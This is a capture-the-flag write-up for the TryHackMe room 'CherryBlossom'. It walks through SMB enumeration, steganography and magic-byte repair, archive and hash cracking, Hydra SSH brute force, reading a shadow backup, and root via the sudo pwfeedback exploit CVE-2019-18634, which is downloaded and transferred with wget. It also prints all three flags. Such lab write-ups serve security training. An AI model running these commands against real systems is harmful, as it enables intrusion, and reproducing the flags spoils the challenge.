---
tags:
  - CTF
  - TryHackMe
  - writeup
  - cherrytree
  - cve-2019-18634
  - fcrackzip
  - hashcat
  - hydra
  - linux
  - magic-bytes
  - shadow-backup
  - smb
  - steganography
  - stegpy
  - sudo-pwfeedback
  - linux-privesc
difficulty: Hard
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
flags:
  flag: THM{054a8f1db7618f8f6a41a0b3349baa11}
  user: THM{cb064113d54e24dc84f26b1f63bf3098}
  root: THM{d4b5e228a567288d12e301f2f0bf5be0}
---

# CherryBlossom — TryHackMe

## Summary
Heavy steganography and file manipulation chain to extract a journal (diary) from a Samba share. The journal contains usernames, a custom password wordlist, and the first flag. SSH brute-force with the custom list gives initial access. A shadow file backup in `/var/backups` yields Johan's hash. Privesc via CVE-2019-18634 — sudo `pwfeedback` buffer overflow.

---

## Flags

| Flag | Value |
|---|---|
| Journal flag | `THM{054a8f1db7618f8f6a41a0b3349baa11}` |
| User flag | `THM{cb064113d54e24dc84f26b1f63bf3098}` |
| Root flag | `THM{d4b5e228a567288d12e301f2f0bf5be0}` |

---

## Enumeration
```bash
nmap -sVC -p- <IP>
# 22/SSH, 139/netbios-ssn, 445/SMB

# Enumerate Samba shares
enum4linux <IP>
# Anonymous share found: contains journal.txt, users: lily, johan

smbclient //<IP>/anonymous -N
smb: \> ls
# journal.txt → download it
smb: \> get journal.txt
```

---

## Step 1 — Steg Chain: journal.txt → PNG → ZIP → CherryTree → Flag

### journal.txt → base64 PNG

```bash
cat journal.txt
# Contains base64-encoded data

# Decode to file
base64 -d journal.txt > output.file
file output.file
# PNG image data → cherry blossom image
```

> [!note] steghide vs stegpy
> `steghide` only works on JPEG and BMP. For PNG steganography, use `stegpy`. This distinction trips up many people who try steghide on PNGs and get nothing.

### Extract hidden data from PNG with stegpy

```bash
# steghide doesn't work on PNG — use stegpy
pip3 install stegpy
stegpy output.png
# Prompts for password — try common passwords or blank
# Extracts a ZIP file
```

> [!warning] Wrong Magic Bytes
> The extracted file has JPEG headers (`FF D8 FF`) instead of ZIP headers (`50 4B 03 04`). Always run `file` on suspicious files -- extensions lie, magic bytes tell the truth. Use `hexedit` to fix.

### Fix ZIP magic bytes

```bash
file extracted.zip
# May identify as JPEG (wrong magic bytes)

# Open in hex editor (hexedit or xxd)
hexedit extracted.zip
# Change first bytes from FF D8 FF (JPEG) to 50 4B 03 04 (ZIP)
```

### Crack and extract the ZIP

```bash
# Crack password-protected ZIP
fcrackzip -v -b -D -u -p /usr/share/wordlists/rockyou.txt extracted.zip
# Password found

unzip -P <password> extracted.zip
# Extracts Journal.ctz (CherryTree file)
```

### Crack the .ctz 7z password

```bash
# .ctz is a 7z-encrypted CherryTree file
7z2john Journal.ctz > ctz.hash
john ctz.hash --wordlist=/usr/share/wordlists/rockyou.txt
# Password cracked

7z x Journal.ctz
# Enter password → extracts the CherryTree XML
```

### Read the journal → Flag 1

```bash
# Open in CherryTree (preinstalled on Kali)
cherrytree Journal.ctd

# Or grep for the flag directly
grep -i "THM{" Journal.ctd

# Journal contains:
# - Journal flag (first flag)
# - Girlfriend's name: Lily (username)
# - Custom password list: cherry-blossom.list
# - Password list also embedded as base64 images in the file
```

---

## Step 2 — SSH Brute-force as Lily

```bash
# Extract cherry-blossom.list from CherryTree embedded images
# (base64-encoded PNG attachments → decode → extract text)
# Or grep for encoded content and decode manually

hydra -l lily -P cherry-blossom.list ssh://<IP>
# Lily's password found

ssh lily@<IP>
cat ~/user.txt
# THM{cb064113d54e24dc84f26b1f63bf3098}
```

---

## Step 3 — Shadow Backup → Johan's Hash

```bash
ls /var/backups/
# shadow.bak — world-readable backup of /etc/shadow

cat /var/backups/shadow.bak
# Contains hashes for root and johan

# Extract Johan's hash
grep johan /var/backups/shadow.bak
# $6$<salt>$<hash>  (sha512crypt, mode 1800)

hashcat -m 1800 -a 0 --force '<johan_hash>' cherry-blossom.list
# Johan's password cracked from the custom wordlist
```

```bash
# Johan cannot SSH in directly (blocked)
# Switch to Johan from Lily's shell
su johan
# Password: <cracked>
```

> [!important] Check /var/backups/ After Every Shell
> `/var/backups/shadow.bak` is a standard Ubuntu backup location that is frequently world-readable. It contains password hashes for all users and is often missed by automated enumeration tools.

---

## Step 4 — CVE-2019-18634: sudo pwfeedback Buffer Overflow → Root

```bash
sudo -l
# Password prompt shows asterisks as you type (pwfeedback is ON)
# This is the tell-tale sign of CVE-2019-18634
```

> [!tip] Asterisks on Sudo = CVE-2019-18634
> If you see `*` characters appearing as you type a sudo password, `pwfeedback` is enabled. In sudo versions < 1.8.31, this is exploitable via a stack buffer overflow. Compile the exploit on your attack box since the target likely lacks `gcc`.

**CVE-2019-18634** is a buffer overflow in sudo's `pwfeedback` option. When enabled, sudo echoes `*` for each character typed. A very long password triggers a stack buffer overflow, allowing privilege escalation to root.

```bash
# Download the exploit (no gcc on target — compile on Kali and transfer)
# Exploit: https://github.com/saleemrashid/sudo-cve-2019-18634

# On Kali:
git clone https://github.com/saleemrashid/sudo-cve-2019-18634
cd sudo-cve-2019-18634
gcc exploit.c -o exploit
python3 -m http.server 80

# On target (as Johan):
wget http://<YOUR_IP>/exploit
chmod +x exploit
./exploit
# Spawns root shell

cat /root/root.txt
# THM{d4b5e228a567288d12e301f2f0bf5be0}
```

---

## Attack Chain Summary

```
SMB anonymous share → journal.txt
  → base64 decode → cherry blossom PNG
  → stegpy → hidden ZIP (wrong magic bytes)
  → hexedit magic bytes → fcrackzip → unzip
  → Journal.ctz (7z encrypted) → john → crack
  → CherryTree opens → journal flag + lily username + cherry-blossom.list

  → hydra SSH as lily with cherry-blossom.list → user flag
  → /var/backups/shadow.bak → johan hash
  → hashcat -m 1800 against cherry-blossom.list → johan password
  → su johan (SSH blocked for johan directly)

  → sudo -l shows asterisks → pwfeedback enabled
  → CVE-2019-18634 exploit → root → root flag
```

---

## Key Concepts

**Magic bytes (file signatures)**
Files are identified by their first few bytes, not their extension. A ZIP file starts with `50 4B 03 04`. If a file has been disguised with JPEG headers (`FF D8 FF`), changing those bytes in a hex editor restores its true identity. Always run `file` on suspicious files before assuming the extension is correct.

**stegpy for PNG steganography**
`steghide` only works on JPEG and BMP. For PNG steganography, `stegpy` is the standard tool. This distinction trips up many people who try steghide on PNGs and get nothing.

**CherryTree .ctz format**
CherryTree saves notebooks as `.ctd` (XML) or `.ctz` (7z-encrypted XML). The `.ctz` extension can be cracked with `7z2john` → john, which requires the `libcompress-raw-lzma-perl` package on Kali if not preinstalled.

**CVE-2019-18634 — sudo pwfeedback**
The `pwfeedback` option in `/etc/sudoers` makes sudo echo `*` per character during password entry. In sudo versions < 1.8.31, this triggers a stack buffer overflow when a very long string is piped to the password prompt. Compile the exploit on your attack box and transfer the binary — the target likely has no gcc. The tell: asterisks visible when typing a sudo password.

**Shadow file backups in /var/backups**
`/var/backups/` is a standard location where Ubuntu stores backups of sensitive files including `shadow.bak` (shadow file backup). These are frequently world-readable by default and contain password hashes for all system users. Always check this directory post-shell.

---

## Tools

| Tool | Purpose |
|---|---|
| `enum4linux` | SMB share and user enumeration |
| `smbclient` | SMB file access |
| `stegpy` | Extract hidden data from PNG files |
| `hexedit` | Modify file magic bytes |
| `fcrackzip` | Crack password-protected ZIP files |
| `7z2john` + `john` | Crack 7z-encrypted CherryTree files |
| CherryTree | Open .ctd/.ctz journal files |
| `hydra` | SSH brute-force with custom wordlist |
| `hashcat -m 1800` | Crack sha512crypt shadow hashes |
| CVE-2019-18634 exploit | sudo pwfeedback buffer overflow → root |

---

## Lessons Learned

1. **Magic bytes override extensions.** Any CTF or real forensic scenario can disguise file types by swapping the header bytes. `file` command first, always. `hexedit` to fix.

2. **Custom wordlists embedded in challenges are always the right wordlist.** The cherry-blossom.list was the key to both SSH brute-force and hash cracking. When a room gives you a custom wordlist, it's not decoration.

3. **`/var/backups/shadow.bak` is one of the highest-value post-shell finds on Ubuntu.** It's often overlooked because it doesn't show in automated enumeration tools. Manual `ls /var/backups/` should be standard.

4. **Asterisks on sudo password prompt = CVE-2019-18634 candidate.** This is a very specific visual tell. If you see `*` characters appearing as you type a sudo password, check the sudo version and pwfeedback setting immediately.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning / service enumeration |
| `hydra` | Brute-force authentication |
| `john` | Password hash cracking |
| `hashcat` | Password hash cracking |
| `enum4linux` | SMB / NetBIOS enumeration |
| `smbclient` | SMB share access |
| `ssh` | Remote shell access |

---

*TryHackMe — CherryBlossom | Pwned*
